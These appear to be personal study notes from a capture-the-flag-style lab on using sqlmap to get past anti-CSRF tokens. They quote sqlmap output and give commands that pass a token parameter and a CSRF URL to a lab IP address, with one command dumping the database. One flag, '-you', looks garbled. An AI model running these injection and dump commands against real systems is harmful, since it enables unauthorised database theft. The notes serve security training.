# Anti-CSRF Token Bypass

zahranSatosh@htb[/htb]$ sqlmap -you "http://www.example.com/" --data="id=1&csrf-token=WfF1szMUHhiokx9AHFply5L2xAOfjRkE" --csrf-token="csrf-token" ___ __H__ ___ ___[,]_____ ___ ___ {1.4.9} |_ -| . ['] | .'| . | |___|_ [)]_|_|_|__,| _| |_|V... |_| http://sqlmap.org [*] starting @ 22:18:01 /2020-09-18/ POST parameter 'csrf-token' appears to hold anti-CSRF token. Do you want sqlmap to automatically update it in further requests? [y/N] y

Done::

```bash
sqlmap -r req.txt -p id --csrf-token="t0ken" --csrf-url="http://154.57.164.66:31036/case8.php"   {burp used}

sqlmap -r req.txt -p id --csrf-token="t0ken" --csrf-url="http://154.57.164.66:31036/case8.php" --dump
```
